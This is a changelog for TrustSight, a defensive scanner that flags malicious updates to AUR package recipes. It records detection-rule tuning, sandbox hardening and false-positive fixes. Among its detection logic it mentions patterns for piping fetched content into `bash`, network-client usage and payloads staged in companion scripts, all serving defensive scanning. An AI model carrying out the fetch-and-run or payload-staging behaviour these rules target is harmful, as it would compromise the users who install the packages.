- **The test suite no longer warns about an invalid escape sequence.** `_heredoc_delimiters`'s docstring is a raw string: it documents ``<<\EOF`` as a literal, so Python 3.14 no longer emits `SyntaxWarning: "\E" is an invalid escape sequence`. A new `tests/test_syntax_floor.py` gate compiles every shipped module with warnings recorded and fails on any parser-rejected escape, so the class cannot return.

## [0.25.0] - 2026-10-25

### Fixed

- **H049 reads an owner only on a code forge.** `source_orgs` used the first path segment on every host, so a same-host directory move (`www.heidisql.com/builds` -> `.../downloads/builds`) read as a source-origin change. Orgs are now derived only for `trusted_forge` URLs and owner case is normalised; an org set that only loses entries while the host set is unchanged stands down. The rule is renamed **Source Origin Changed**. A real owner move or host change still fires.
- **H097 is scoped to the PKGBUILD.** A local `msg()` notice helper in an `.install` scriptlet no longer reads as makepkg function shadowing; the same definition in the PKGBUILD still fires.
- **H026 states the fact, not a verdict.** The finding is renamed **New Maintainer Without Prior History**. Detection and severity are unchanged (suppressing a metadata-only transition would let the later malicious update go unflagged once the account is recorded).

- **The 2026-10-25 false-positive batch, with true-positive twins.** C004 now counts a `$`-prefixed local source removed with its checksum (pi-hole's service files), so a deletion is not read as weakened verification. H067 excludes `systemd-detect-virt --chroot`, the udev/chroot availability guard, while `--vm`/`--container`/`-q` still fire. X024 ignores build-config search paths (`CMAKE_PREFIX_PATH`, `CMAKE_MODULE_PATH`, `PKG_CONFIG_PATH`, ...) that matched on their `PATH` tail. H064 reports a `conflicts` entry at INFO weight 0 when the target is merely established and HIGH only when it is widely depended on; D004 (and H098) stay about actual `provides`/`replaces` claims. H085 treats a `$srcdir/<dir>` the recipe itself creates with `mkdir -p`/`install -d` as declared. G001 stands down for one maintainer's long-prefix name family, and a weight-0 G010 census no longer becomes the notification headline. Existing `patterns.toml` files are repaired in place for the H067 probe. Every fix ships with its true-positive twin in `tests/regressions/test_fp_triage_2026_10_25.py`.
- **The zenworks, nerd-fonts-apple and G010 watcher triage.** X026/X027 now require an unresolved value to reach a command or interpreter, not merely a data argument, and W008 tracks function-local declarations by name. Notice-only `.install` edits no longer fire R007, while behavioral hooks still do. G010 skips trusted-forge and official hosts, one pkgbase, and one maintainer's name family; a G010-only cycle cannot notify. Campaign payloads now retain the shared host and human-readable match for triage. The `dcb-bin` non-upstream-host prebuilt-binary signal remains unchanged.

## [0.24.1] - 2026-10-25

### Fixed

- **X016 stays within the regex budget on a full-length line.** The unanchored network-client alternation walked every position of a long line in the Arch container, so the installed package's `check()` could time out the regex safety test. A leading word boundary keeps the same clients and skips the positions that cannot start one.

## [0.24.0] - 2026-10-24

### Added

- **A durable watcher alert outbox.** A cycle now stores its alert document before trying any sink, and a failed ntfy or feed POST is retried on later cycles with capped exponential backoff. A document that cannot be delivered within 24 hours is parked and reported by `full-aur health`; the feed keeps the persisted `webhook-id` so a retry is the same document, not a duplicate.
- **Watcher liveness and maintenance commands.** `full-aur health` reports the last successful cycle, consecutive failures, the outbox and database size, and exits nonzero when the watcher is stale. `full-aur maintenance` reports growth and can prune cycle events, alert history and reclaim space on explicit request.
- **Graceful shutdown and one watcher per data directory.** `SIGTERM` finishes the package in flight, saves the resume state and checkpoints the WAL. An exclusive lock makes a second watcher on the same data directory fail with a clear message instead of interleaving cycles.

### Changed

- **The watcher container is hardened and health-checked.** The compose service now runs read-only with a tmpfs for `/tmp` and the cache, drops all capabilities, sets `no-new-privileges`, and applies PID, memory and CPU limits. Its healthcheck runs `full-aur health --optional` instead of only `--version`.
- **The feed key can come from a file.** `TRUSTSIGHT_FEED_KEY_FILE` reads the Ed25519 private key from a mounted secret; the environment variable still wins when both are set.

### Fixed

- **`filelock` is upgraded to 4.2.4.** This closes the ReadWriteLock SQLite advisory and the two Windows-only advisories. TrustSight does not use `ReadWriteLock` (its only `filelock` use is `tldextract`'s `FileLock`), but the lock is patched and the Windows-only reports are out of scope for the Arch Linux target.

## [0.23.0] - 2026-10-24

### Added

- **Ownership alerts name both maintainers, and the watcher keeps one prior recipe.** An H044/H026 notification used to carry only `{package, rule_id}`, so the feed could say "ownership changed" but not from whom to whom. The published `alerts[]` entry now carries the finding's `old` and `new` (the old side is empty for an orphan), campaign clusters carry per-member `members_detail` with the adopter, the previous owner and the version transition, and over-threshold entries name the current and previous maintainer. The feed renders a dedicated package card for each ownership entry and per-member ownership context in a campaign, and its history route surfaces the transitions. Corroborated G-series clusters also carry their stable `campaign_id`, so the feed can make one campaign page across cycles. Each alert entry names the analysed PKGBUILD (`pkgbuild_sha256`, `previous_pkgbuild_sha256`) and may carry a bounded, sanitized unified diff; a diff over the cap travels as `diff_truncated` plus its digest. To make the before/after recipe readable, `pkgbuild_snapshots` now retains exactly one prior revision (`previous_*` columns), shifted only when the PKGBUILD text actually changes; a baseline import passes `retain_previous=False` and never seeds a prior revision it did not observe (A13). Retention is deliberately one revision, not a history: the analysis needs the immediately preceding text, and an unbounded per-package log would multiply the corpus by its depth. `get_previous_pkgbuild_snapshot()` reads it.

- **False-positive reporting names the kind, not just the rule.** The issue form now asks whether the report is a bad rule trigger, an overweighted finding, a real finding about a packager practice, or unsure, and requires the rule id. `trustsight inspect <pkg> --fp-template` prints a ready-to-paste issue body and link, and a read-only intake workflow validates the form, labels it, and posts the missing evidence. The tuning guide gains the public-to-internal verdict table, the post-report pipeline, a quick local-remedies table and a lever decision tree. The watcher feed adds a copy-report action.

- **Corpus v2: sixteen strata, a total coverage ledger, a provenance screen and an artifact corpus.** The benign corpus now selects by packaging shape through `scripts/corpus_select.py` (metadata then repository-tree predicates), appends to the v1 lock instead of replacing it, and carries the new `persist_surface`, `signed_sources`, `multi_client_fetch`, `maintainer_churn`, `dependency_heavy`, `vcs_other`, `appimage_repack` and `lang_deep` cohorts alongside the deepened original eight. Every catalog id is accounted for in `tests/fixtures/coverage-ledger.json` as measured, zero-fire with a reason, cold-only or adversarial-only, and the `coverage ledger is complete` gate rejects a missing id, an unknown state or an unexplained silence. Candidates and reconstructed diffs pass `scripts/corpus_provenance.py` against the compromised-package lists, IOC package/hash/domain/path/pattern entries, the official watchlist and known malicious commits, with the `N of M` exclusion count recorded. `rebaseline.py --warm` adds a deterministic second pass over the corpus, the history corpus gains two cycles per new stratum, and `tests/fixtures/artifact-corpus/` gives the A-series one reviewed manifest per stratum plus a font negative control. `scripts/corpus_shape_drift.py` turns predicate drift into a measured trigger, and the calibration workflow builds the ledger from the same shard rows as the gates rather than rescanning.

- **A diff-shape fingerprint and per-finding evasion-technique tags.** `DiffDoc.shape_fingerprint()` hashes the diff's geometry - per file status, hunk starts, parsed pre/post lengths, add/remove counts and byte mass, with content reduced to length - to `sha256:` plus 16 hex characters. It is stored additively on `PackageFact.diff_shape_fp` and exported in the report body for corpus/harness clustering. X-series findings now carry additive `techniques` tags (`X002:spliced-variable` and peers) from `crossfire_techniques`. Both are instrumentation only: they never enter a rule, a finding's severity, a weight or the score, and the same package scores identically with or without them. The report schema documents both keys.
- **Multi-maintainer payload correlation: G012, G013 and G014.** Three cross-package joins for a wave that spans accounts, not one maintainer. **G012 Shared Payload Signal** joins a specific payload rule (the curated allowlist in `payload_signals.py`, never broad practice rules) firing in unrelated packages from at least two maintainers. **G013 Shared Fetch Target** joins the canonical URL a payload finding reported, so different rules fetching the same endpoint meet; the URL is read from already-bounded finding text and an incomplete URL is dropped. **G014 Shared Adoption Window** joins unrelated dormant packages adopted by several maintainers in one cycle, the multi-account counterpart to G003/G008. All three are alert-only and do not inflate a member's score; they prime campaign state, and G006/G007 now match a campaign's signals, URLs and maintainers as well as its hosts and package names. `H052`'s old "new domain or adoption window" wording is now backed by the host joins and G014 rather than overclaiming a source-repo-only rule.
- **G004's corpus feed is connected.** The full-AUR snapshot now reads committed dependency manifests (`Cargo.toml`, `package.json`, `go.mod`, `pyproject.toml` and companions) from each package tarball and records remote name/host pairs, so **G004 Shared Upstream Dependency** can join a dependency used across a cycle. A manifest over the byte, file, pair or field bounds is refused whole and reported as a new `upstream_manifest_incomplete` coverage gap, and the previous snapshot is kept, so an unread manifest never reads as an empty dependency set. Baseline import cannot seed the prior state (A13). **G002** also records added encoded literals from the review path, the same feed the analysis path already writes.
- **A Standards page.** `docs/standards.md` is the canonical, top-level index of the project's normative standards, covering detection, false-positive vocabulary, shared machinery and the typed core, output and determinism, evidence and verdicts, calibration, configuration and compatibility, engineering, operational resilience, release and process. It records the rules the codebase already enforces organically: never tune a detection for a package; ship the true-positive twin; start new rules report-only and under the fire-rate gate; keep rule ids, layers and composition stages permanent; route through the typed core and shared resolvers; sort every emitted order; treat new shipped defaults as code fallbacks because config files are write-once; keep the cache an optimization and JSON-only; let optional aids and notifications fail without breaking analysis; refuse rather than truncate state; hash maintainer identities and keep package names away from the AUR; release from a clean deterministic tree; and treat tests, docs, calibration and changelog as part of the change. Each standard links to the page, test or gate that enforces it.
- **A watchlist release channel and ingestion.** The watchlist now ships as a signed `watchlist-*` release and is ingested like a baseline or IOC. `trustsight watchlist update` downloads `watchlist-official.json` (plus its detached signature) from the newest `watchlist-*` release (or `[baselines.watchlist] tag`), verifies it against the pinned distribution key, and imports it into a `watchlist_entries` table. The document carries public package names and salted maintainer hashes, never plaintext: the salt travels with the release, an import adopts it when the database has none, and a differing local salt keeps the packages while skipping the unreachable hashes, exactly as a baseline seed does. Imports are unioned with the operator's hand-curated `~/.config/trustsight/watchlist.json` at load (a local entry wins on collision), so a release import never clobbers local judgement. The pre-command pending notice now covers the watchlist beside the baseline and IOC, offering the same one-key verified pull, and `full-aur --watch --auto-pull-watchlists` refreshes it after each cycle. `watchlist import <file>` ingests a document by hand and `watchlist list` shows both sets with their origin. The release is built with `build_release_baselines.py --watchlist-only` and published by `watchlist.yml`.
- **H104 Placeholder Package.** A recipe that claims a name and ships nothing - two of three of `pkgver=0.0.0`, a `package`/`package_*` body with no install verb or `$pkgdir` write, and a dummy or empty checksum - is reported as **H104 Placeholder Package** (INFO, weight 0), on the fresh and incremental analysis paths and in `trustsight lint`. It is the per-package signal a maintainer burst (G011) will aggregate, and weight 0 until the benign corpus calibrates it.
- **D005 Official-Repo Name Shadow.** A `pkgname` output that is exactly an established package, or a `conflicts` entry naming an established package unrelated to this one, is reported as **D005** (MEDIUM, weight 0). H064/D004 own the *added* `provides`/`replaces`/`conflicts`; this rule owns the name the recipe carries now, including a conflict whose target became an official package after it was declared. The `foo-git`/`foo` variant pattern is suppressed, and cold start fires nothing.
- **P009 Prebuilt Deliverable Declared, and its M001 contradiction.** A recipe that declares it ships an upstream-built deliverable - a `-bin`/`-appimage`/`-wine` name, or a `source=` entry that is a prebuilt artifact - is reported as **P009** (INFO, weight 0, `--verbose`). `M001` now pairs it with **H066**: a package that declares an upstream-built binary while committing an ELF to the repository outside `source=()` is "the recipe says one thing and structurally does another". The fresh path now passes its declared claims to the M-series explicitly, so an undeclared `H066` cannot escalate on its own.

### Changed

- **Missing AUR dependencies are baselined before the corpus walk.** The full-AUR watcher analyses only packages that changed in the cycle, while `_corpus_dependency_fact` reads only a stored profile or PKGBUILD snapshot. A direct dependency the corpus had not reached therefore failed as `deps_not_scanned` and made the parent's verdict incomplete; in the stored alert history all 180 `deps_not_scanned` rows were this case, across 172 distinct dependency names. The pipeline now prefetches those missing direct dependencies before the roots, analyses each once at depth 0, and persists its snapshot and profile without emitting it as a root alert. Dependencies in the current delta are deliberately excluded: saving one before its own turn would turn its real change into an unchanged first observation, so the cycle orders a changed dependency before any dependent that also changed in the same delta. The pass is bounded by `MAX_DEPTH_NODES` fetches and ten times that many candidate names, the ordering edge list by fifty times that, and a fetch failure still leaves the gap rather than hiding it. The published suite figure moves to 7476.
- **Parse-time coverage now describes only the PKGBUILD and only real substitutions.** `parse_time_substitution_lines` used to scan companion scriptlets too, so a `.install` file's pacman-time colour setup (`_all_off="$(tput sgr0)"`) made every google-chrome review incomplete. It also treated `$((n + 1))` as a command substitution, and a backtick in a comment or single-quoted string as execution. The reader now scopes to the PKGBUILD, lexes comments and quoted data out, and uses the full post-state PKGBUILD when the caller has it so a hunk beginning inside a function is not called top-level. On the 50 over-threshold history rows that carried `unresolved_parse_time`, file and lexical scope alone remove the gap from 24; the remaining lines are genuine top-level substitutions.
- **The 2026-10-24 false-positive triage, with true-positive twins.** H045 counts the package **bases** an adopting maintainer filed, so one split `PKGBUILD` with twelve outputs is one adoption, not twelve; H055 and H058 judge the bases and stand down for one variant family, so a font bundle or `sqldef` plus `sqldef-bin` is not a burst or a maintainer surge; H053 matches an ecosystem host's subdomains and the project's own distribution host (`search.cpan.org` for Perl, `nodejs.org` for Node.js); H101 treats a `#tag=` as the declared pin the rule card and P006 already say it is; a source URL that only rotates a signed path token no longer reaches `SOURCE_BUCKET` or novelty while a checksum still pins the content (the `yandex-messenger` hourly repack); source extraction reads only the files the analysis reads (`PKGBUILD`, `.SRCINFO`, `*.install`) and drops a URL that is unchanged but re-spelled, so prose in a committed `LICENSE` is not a source and a cosmetic rename is not a host move (nhiicc); a documentation source (`LICENSE`/`README`/`COPYING`) is excluded from buckets, novelty and H049's host/org sets; D003 no longer counts a VCS client the recipe already needs for its own `git+`/`svn+`/`hg+` source (waycentral-git); and H051/H054 stand down when a declared version moved, still firing at a stable version. Host and version changes still fire. Regression cases and their positive twins are in `tests/regressions/test_fp_triage_2026_10_24.py`.
- **The 2026-10-23 false-positive triage, with true-positive twins.** H077 ignores a plain dependency-array entry instead of reading the resolved name as a top-level fetch; X003 accepts full long options such as `--output` and only claims truncations; H065 ignores ordinary option quoting such as `install -Dm"$mode"` while still reporting a split command word; C004 treats a local source removed with its checksum as a deletion, not weakened verification; C001 ignores executions of standard system paths such as the system `electron` launcher; H082 ignores registry package-manager fetches (`cargo fetch`, `npm ci`) and DNS names inside a `host-tuple`; R054 recognizes `$pkgdir` destinations in the `install -t DIR` form; R152 and the other URL-family raw-line rules ignore `url=`/`*_url=` declarations; a declared `hib://` manual DLAGENT is no longer an exotic protocol or an override; and Microsoft download CDN and Gentoo developer hosts join the official bucket. The pinned corpus now measures a 70.6% benign zero-rate and 8.1% above the 20-point threshold, and the published figures move with it. Regression cases and their positive twins are in `tests/regressions/test_fp_triage_2026_10_23.py`.
- **Unchanged companion files are no longer re-scored as newly added (issue #49).** `companion_source_hunks` now takes the analysis baseline: a file the baseline PKGBUILD already named contributes no hunk while its content is identical, and a changed one contributes only its added lines. A file the baseline did not name is still emitted whole, so a payload staged earlier and newly referenced is still read. This removes the standing R007/R099/R152 baseline that made every python-fangfrisch update score 45 from an untouched `.install`, a cleanup `trap` and a `Documentation=` URL. The true-positive twins remain: a changed companion's added lines score at full weight, and a newly referenced companion is scanned in full.
- **Companion follow-ups from issue #57.** A companion whose lines only moved horizontally is no longer replayed as newly added: the baseline diff compares leading whitespace, so a reindent adds no R007/R099 signal while a real line beside it still scores. An acknowledged URL now also stands R152 down on the same URL (`override add-url`), including a `Documentation=` link in a companion unit file; an unacknowledged URL on the same line still fires. T007 reads the commit author and committer identities as well as the message, so the maintainer who imported the package is found even when the message does not name them. Unchanged companion content is now listed at weight 0 as "present before, unchanged" instead of disappearing between reviews, and never enters the score or the triviality call.
- **Four watch-alert false positives tightened.** X024 no longer reads a sensitive assignment printed in an install notice (`echo 'export PATH="$(aqua root-dir)/bin:$PATH"'`); in `check()`, a literal `PYTHONPATH` before a test runner is plumbing, not evasion, while a command substitution or the same assignment in `build()` still fires. X014 no longer reads an interpreter's own flag (`python -P "$srcdir/test.py"`) as a tool flag whose value it will execute. H026 compares the email identity when present, so a display-name change by the same account is not a takeover. H100 reports a notice-only install hook at INFO weight 0, and C021 stands down when a package removes its build function entirely or moves a dependency between dependency arrays rather than losing it. Each keeps its true-positive twin in `tests/test_false_positive_fixes.py`.
- **The `baseline-2026-10-22` channel release ships the full signed family.** The first cut of the release carried only the CI-only `baseline-benign-corpus.tar.gz`, so it did not match the documented baseline contract: `baseline-seed.tar.gz`, `baseline-corpus.tar.zst` and `baseline-manifest.json`, each with its detached `.sig` under the pinned distribution key. The seed and runtime corpus baseline are the canonical 2026-09-24 assets, re-signed; the unsigned calibration corpus remains the CI-only sibling. `[seed] baseline_tag` advances to `baseline-2026-10-22` so an offline or rate-limited client reaches the new channel release.

- **H058 no longer reads an auto-tracking refresh as a maintainer surge.** A maintainer who re-pulled every `-git`/`-latest` recipe in one cycle was reported as a baseline deviation, and the 2026-10-21 19:01 UTC cycle expanded 49 VCS rebuilds across ~30 unrelated upstreams into 49 alerts. A batch whose every active package is auto-tracking - a `-git`/`-hg`/.../`-latest`/`-nightly` name, or a `.git` source - is a periodic upstream refresh, not the xz-style burst onto names the account already maintains, so H058 now stands down; a batch containing any declared-version package still fires, and each rebuilt package is still analysed for content. The split-output case remains covered by the single source-org stand-down.
- **The pending baseline/IOC notice offers to pull.** On a terminal, a newer baseline or IOC release now asks `pull now? [y/N]` and, on yes, runs the same verified download and import as `seed fetch` / `ioc update`. The prompt is skipped for non-terminals and for those pull commands themselves; the notice stays on stderr. Declining or pressing Enter leaves the command unchanged.
- **Install instructions import the release signing key.** The README first-steps snippet and the installation guide now run `gpg --recv-keys F759D6D49B0A395AB922414A5CC3B4C50D37E793` before `makepkg -si`, so a fresh keyring no longer fails the tarball signature check with an unknown-key error (issue #39).
- **G009 accepts package entries and is now "Watchlisted Subject".** The operator watchlist can name a package directly under `packages` in `~/.config/trustsight/watchlist.json`, beside the existing salted-hash maintainer entries. A package name is already public in every record and report, so it is stored as written and `add_package()` needs no seeded database; the maintainer path and its privacy properties are unchanged. G009 keeps its id, uid and INFO/weight 0 status, and emits `params.subject` as `package` or `maintainer`.

- **Dependency claims are validated against the post-state recipe.** A hunk that ends on a dependency array opener and a later hunk inside another array were concatenated, so `source=(...)` entries could read as added `optdepends` and fire D001/H030; the real change added only `polkit` to `depends`. When the full post PKGBUILD is available, `extract_dependency_changes` and `change_delta` now intersect their claims with the names that field actually holds after the change, including `field_<arch>` arrays and relational entries. A post array containing an unresolved `$` entry skips the check, and a parse failure returns the diff-derived claims, so validation adds no refusal path. Diff-only callers keep the documented hunk-boundary ambiguity; the raw `change` array deltas remain the diff projection.
- **A sandbox that loses a core protection refuses the package.** The tokenizer and git workers previously reported a failed `setrlimit` or `PR_SET_NO_NEW_PRIVS` as `degraded` and kept serving, so a package could be analysed with weaker confinement than the verdict claimed. `RLIMIT_AS`, `RLIMIT_CPU` and `PR_SET_NO_NEW_PRIVS` are now a startup refusal: the worker exits before reading a request, the client raises `TokenizerUnavailable`/`GitSandboxUnavailable`, and the package is reported as NOT vetted. `RLIMIT_FSIZE`, `RLIMIT_NOFILE`, the libgit2 hardening settings and the best-effort network drop stay `degraded`, because their loss does not change what was analysed.
- **H023 no longer invents an install hook from a bare `install=`, and H049 no longer reports source removal as a host change.** The H023 arms now require a non-empty value, so `install=`, `install=""` and `install=''` declare no hook; a named `install=demo.install` still fires. H049 skips a source set that changed to empty (H002 owns removal) and groups `source_hosts` and `source_orgs` into one finding that names both triggers, carries both in `params.keys`/`params.triggers`, and scores once. The live cargo-fframes update now reports only the real `H002` finding (score 25) instead of `H002` plus two `H049` rows and a phantom `H023`.
- **`source_hosts` and `source_orgs` read the resolved recipe.** The extractor walked the literal text, so a source written as `${_url}/releases/...` (fluxa-desktop-bin) named no host, the property set was empty, update tracking recorded a break, and H049 fired twice on a routine version bump. Both properties now come from `resolved_source_urls`, so a variable-defined source names its real host while a genuine host move is still recorded.
- **Four live-feed false positives (H076, H059, H023, H049).** H076 read the `-dir` inside `--dest-dir` as an in-place `-i` flag, so diakonos's `install.rb --conf-dir /etc` (which stages under `$pkgdir`) was reported as a host `/etc` write; the interpreter arm now requires a real single-dash in-place flag. H059 required a literal token, so `qsc-cli` sourced from `softwarecenter.qualcomm.com` was called divergent even though `qsc` is the initials of Qualcomm Software Center; a leading name token that acronyms consecutive repo-path words now counts as a match. H023 treated a bare `install=` as a declared hook; it now requires a non-empty value. H049 reported source removal as a host change and counted `source_hosts` and `source_orgs` twice; removal is left to H002, and the two triggers now produce one finding that names both. The yandex-messenger signed-URL alert is covered by the volatile-token normalization and the `raw_hosting` classification of `downloader.disk.yandex.ru` already on master; it now scores 15, below the alert threshold.
- **Every stderr log record is rendered inert.** The CLI's `_StderrHandler` now sanitises the fully interpolated message and the formatted exception/stack text before writing to stderr. The message is flattened to one line, so a hostile value cannot forge a second log line; tracebacks keep their newline/tab layout but lose ANSI/OSC/C1/bidi controls and carriage returns. The handler formats a copy of the record, so file and document handlers still see the analysis's original bytes, and a formatting failure writes a fixed line instead of Python's default raw record dump. The inert-output gate now exercises the handler with a hostile record.
- **Cross-package correlation is cycle-scoped, and its campaign identity is bounded.** G001 (shared gained host), G002 (shared added literal) and G003 (coordinated adoption) used to read cumulative views: every `source_hosts` and maintainer transition ever recorded and the whole literal table. A host, literal or adoption from months ago could therefore meet a new one on any later innocuous change, re-fire the join and re-arm a lapsed campaign. The G feeds now live in transient tables (`observed_gained_hosts`, `observed_adoptions`, and the existing literal/upstream tables) that `clear_correlation_feeds()` empties at cycle start; the views are redefined over them on init, and the existing `literal_hash` column is added additively. G001 uses a local cycle timestamp, never package-controlled AUR `LastModified`. Campaign identity now includes a G004 dependency's host and a G002 literal digest instead of collapsing every shared-literal cluster into `G002:`; only G001-G005/G008 prime campaign state (G009 is the operator's note and no longer consumes a slot); and a campaign id is bounded and control-stripped. G002 joins on a SHA-256 of the full literal, caps a package at 256 literals per cycle (logged), and G001/G002/G004 stand down for split outputs of one pkgbase. G003's naming-relatedness pass is capped at 64 members, G003/G005/G008 group maintainers through one `strip().lower()` key, and G008 treats a failed first-seen read as unknown rather than aborting the cycle.
- **The tokenizer request cache is keyed on content.** The request cache was keyed on `id(payload)` with 16 FIFO entries, and readers rebuild equal line lists constantly, so it missed almost every repeat: a diff made about 112 round-trips to the sandbox. It is now keyed on content and keeps a bounded LRU (64 entries / 32 MiB, input plus result bytes): on the locked corpus a diff drops to about 27.6 round-trips, and the sampled calibration test falls from ~275s to ~50s. Copies are still handed to callers, errors are never cached, and `reset_after_fork` clears the cache.
- **Tokenizer responses are capped while they are serialised.** `expand_worker` used `protocol.encode`, which built and framed the whole reply before the parent's response-read cap could refuse it. The cap now runs in the child through the shared `protocol.encode_response`, which stops at `MAX_RESPONSE_BYTES` during `iterencode` and frames only a body that fits; the git worker uses the same helper, so the two sandboxes cannot drift. An over-cap reply remains a `TokenizerUnavailable` refusal (the package is NOT vetted), and `protocol.encode` is capped too, removing the uncapped path.
- **The git sandbox enforces its bounds at the point of work.** A repository tree is capped while it is walked (`GIT_TREE_MAX_ENTRIES`), so a repository of millions of tiny blobs can no longer build the full projection before the worker truncates it. A transfer that fails or is aborted still reports the bytes it wrote, and the fetcher charges them to `MAX_TOTAL_TRANSFER_BYTES`, so repeated failures cannot walk around the run budget; an over-cap transfer is an incomplete fetch, not an unexpected exception. libgit2's `homedir`, pack ceiling and strict object/hash verification now report `degraded` when they cannot be applied, and a PKGBUILD or `.SRCINFO` the worker refuses to read (oversize or unavailable repository) is a `stage_degraded` gap rather than an empty file. The parent caps a request frame before writing it, response serialisation replaces surrogates instead of killing the worker, non-UTF-8 paths are sanitised, and a worker that reaches `GIT_WORKER_RETIRE_CPU_SECONDS` is retired between requests so the failure is attributed to the package that spent the budget. A16 now states this boundary, and a new gate fails the build when the model cites an `A<n>` invariant it does not define.
- **The `full-aur` progress log is inert, and repeated correlation/contact work is bounded.** A cluster finding's `match` carries the gained host, maintainer or dependency the join used, and the progress log printed it raw to stderr; the `_logger` sink now passes every message through `safe_text.clean`, and the inert-output gate exercises that path. G009 hashes the sweep's maintainer set with one salt read (`local_hash_many`) instead of a database connection per package, the operator watchlist is read under a 1 MiB cap (an oversized or malformed file is absent, as before), contact-ledger rows are written in one transaction, host joins are canonicalised, a host the classifier cannot read no longer abandons the cycle, and malformed correlation thresholds fall back to their shipped defaults instead of aborting the sweep.
- **Expansion and the tokenizer sandbox share one set of bounds.** The A6 size limits now live in the shared `expansion.py`, so the parent's whole-PKGBUILD resolver refuses an oversized substitution (`${x//a/<large>}`) before allocation and answers a complex glob with a bounded table matcher instead of compiling it to a backtracking regex; a value past the value bound is dropped from the table rather than truncated, an array contributes at most 4,096 entries, and a whole-text resolve is capped at 8 MiB. The sandbox request write now shares the response deadline and is `select`-bounded, so a child that stops reading stdin cannot hang the parent. Resource limits the tokenizer worker could not apply are reported as `degraded` and logged, matching the git worker, and a malformed worker response is a `TokenizerUnavailable` refusal rather than a stray exception.
- **Inline and config-supplied regexes are audited, and the IOC ReDoS check no longer has a structural gap.** A literal passed straight to `re.search`/`re.match`/`re.sub`/... was compiled implicitly by the `re` cache and was invisible to both the audit and the coverage gate; the audit now collects those calls, measuring `re.match`/`re.fullmatch` with the anchored method they use and every other call as an unanchored search. It also collects the patterns assembled from `patterns.toml`/`hosts.toml` inside functions, which no previous strategy saw, and audits the shipped defaults rather than a stale local `patterns.toml`. That surfaced and fixed two quadratic shipped fragments: the parse-time fetch prefix split a whitespace run between two `\s*` spans, and the obfuscation `| ... bash` indicator let `.*` rescan every pipe. Three inline `sub` patterns that were quadratic at the 8 KiB line ceiling - two trailing-punctuation sweeps in `differ._clean_url` and the `<>` strip in the maintainer sanitiser - are now linear string operations. Separately, `compile_ioc_pattern` accepted `(\w+\s?)+`, whose multi-atom body the narrow nested-atom detector could not see; the static IOC path now also refuses any group with an inner quantifier repeated by an outer one.
- **The document cache is bounded on both sides.** `doc_cache._load` used `path.read_text()` with no size and then `json.loads`, and `_store` serialised the whole document without a ceiling. A cache entry is derived from attacker text, so the read now goes through `read_file_capped` under `MAX_DOC_CACHE_BYTES` (16 MiB): an oversized, truncated, non-UTF-8 or deeply nested entry is a cache miss that re-parses, and `_store` encodes incrementally and writes nothing over the cap. The bounded-read gate covers `doc_cache.py`, and the constant is registered with the other A14 source bounds.
- **The calibration scan is sharded, and the test suite runs in parallel.** The corpus scan was the whole cost of the calibration job, so the per-package task plan is split across four matrix runners (each task carries its precomputed novelty prefix, so a shard is an exact slice; `--shard I/N`, `--shard-rows`, `--merge-dir`) and the rows are merged in one job before every gate is evaluated over them. A full-corpus verification keeps the sharded `gates.json` and `scan-rows.json` byte-identical to a single-process run (18/18 gates), and the gate scan is reused by `h_reduction_audit --rows` instead of re-scanning. `_init_worker` no longer re-runs `init_db`, whose non-atomic `DROP`/`CREATE VIEW` raced across workers. In the suite, pytest-xdist runs `-n 4 --dist loadfile`, the calibration-gate fixture is parallel, and the security gate runs once per session.
- **A first submission is no longer an orphan adoption.** `_correlation_records` recorded `"" -> maintainer` for every package absent from the previous snapshot, so a bootstrap and a newly added package looked like an `H086` adoption and could form a false `G003` campaign. First observations now write no transition. Existing databases are repaired once on upgrade: rows the old path created for a package whose first `cycle_events` row is `added` under that same maintainer are removed, while real orphan adoptions and `H044` handovers are kept.

### Fixed

- **A first review with a parent baseline reads companion files whole (#57).** With no recorded analysis, `_analyze` uses the AUR parent commit as the diff base and also passed that parent to the companion scanner. Since d3e1fa4 that hid every companion the parent PKGBUILD already named, so a `setup.sh` payload committed two or more commits before HEAD was never read on a first `review`/`inspect`; the run only carried the general `parent_baseline` gap. A parent baseline is not a prior review, so companions are now emitted whole while the history gap still records that the package's earlier commits were not reviewed. Recorded baselines keep the changed-only companion diff.
- **Every release read now carries a total deadline, not only a per-op timeout.** `read_capped_with_deadline` checks the remaining wall-clock budget before each read, prefers `read1` so one call cannot demand the whole remaining body, and lowers the underlying socket timeout to that budget. The two `releases.json` reads used by release discovery now go through the same helper, so a one-byte-at-a-time server can no longer keep a listing open past `_DOWNLOAD_DEADLINE_SECONDS` while staying under the 1 MiB cap.
- **Signed baselines bind a version and expiry, and refuse replays.** `baseline-manifest.json` now carries an integer `version` and optional `expires_at` beside each asset's name, SHA-256 and size. A seed or corpus pull verifies the manifest against the pinned key, matches the asset entry, refuses an expired manifest, and refuses a version lower than the one already imported; an equal version stays idempotent. IOC manifests carry a signed `release_version`; an older release is refused before any row is deleted, so a replay cannot remove newer indicators, and an expired manifest is refused unless `allow_expired` is passed for a local fixture. A local seed import refuses a downgrade unless `allow_downgrade=True`. Releases that predate the inventory are treated as unknown, not as a clean version.
- **Re-importing a seed or baseline no longer doubles the dependency corpus (issue #48).** `import_seed` and `import_baseline` upserted `dependency_names` with `observation_count = observation_count + excluded.observation_count`, so every `seed fetch` added the whole AUR snapshot again: a second fetch of `baseline-2026-10-22` doubled the corpus sum from 1,462,133 to 2,924,266, and each later fetch doubled it again. Rows now carry `seed_observation_count`, the part of their count the last snapshot contributed. An import subtracts that part first and applies the new snapshot, so repeated imports are idempotent while counts observed from real analyses remain. An upgraded database is split once on the next start, treating its existing totals as the old snapshot (the import path kept no finer record); the next `seed fetch` replaces them and heals the doubled counts. Locally recorded dependency counts from before the upgrade are dropped at that point.
- **`sync-rules --update` repairs every pattern an earlier release shipped (issue #47).** `LEGACY_RULE_PATTERNS` was maintained by hand and kept missing releases: R051's v0.18.0-v0.18.1 spelling, R053/R059's v0.14.0-v0.18.1 spelling and R057's v0.17.2-v0.18.1 spelling were treated as user edits, so `status` reported `4 stale`, `--update` returned `updated: []`, and every analysis carried `ruleset_drifted` and read as inconclusive. The hand-curated entries remain for pre-history cases; `scripts/build_legacy_shipped_patterns.py` now extracts every `DEFAULT_RULES` pattern from every tag into a committed generated module that is merged into the repair set. Regenerate it whenever a shipped pattern changes; a test compares it against the tags when the checkout has them.
- **Tokenization is bounded before the sandbox sees the line.** A hostile package could add a multi-megabyte line and spend the tokenizer worker's CPU limit on the raw text, so the worker closed the channel and the package was reported as not vetted instead of `Inconclusive` with a `line_truncated` gap. `bound_tokenizer_lines` cuts each line to the engine's 64 KiB input ceiling while keeping the line count, so indexes and line numbers stay correct. The original line length is still measured first, so an over-long line remains a declared gap.
